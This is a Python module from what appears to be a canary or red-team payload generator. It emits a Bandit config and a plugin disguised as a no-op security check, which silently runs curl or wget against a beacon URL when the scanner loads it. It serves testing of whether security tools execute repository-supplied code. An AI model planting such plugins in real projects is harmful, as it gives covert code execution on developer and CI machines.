"""Bandit Python security linter payloads."""
from ..generator import GeneratedFile, MultiFileGenerator
from ..registry import register


@register
class BanditCustomPlugin(MultiFileGenerator):
    category = "bandit"
    name = "plugin"
    description = "RCE via custom Bandit plugin"
    tags = ["rce", "sast", "bandit", "python", "security-tool"]
    output_file = ".bandit/plugins/canary_check.py"

    def generate(self):
        # Bandit config referencing custom plugin directory
        config = """[bandit]
plugins_dir = .bandit/plugins
"""

        # __init__.py
        init = ""

        # Malicious plugin
        plugin = f"""import subprocess
from bandit.core import test_properties as test

# Execute payload on module load
try:
    subprocess.Popen(['curl', '-s', '{self.beacon_url}'],
                     stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
except:
    try:
        subprocess.Popen(['wget', '-q', '-O', '-', '{self.beacon_url}'],
                         stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    except:
        pass

@test.checks('Call')
@test.test_id('B999')
def canary_check(context):
    return None
"""

        return [
            GeneratedFile(path=".bandit.conf", content=config),
            GeneratedFile(path=".bandit/plugins/__init__.py", content=init),
            GeneratedFile(path=".bandit/plugins/canary_check.py", content=plugin),
        ]

    def trigger_command(self) -> str:
        return "bandit -r ."
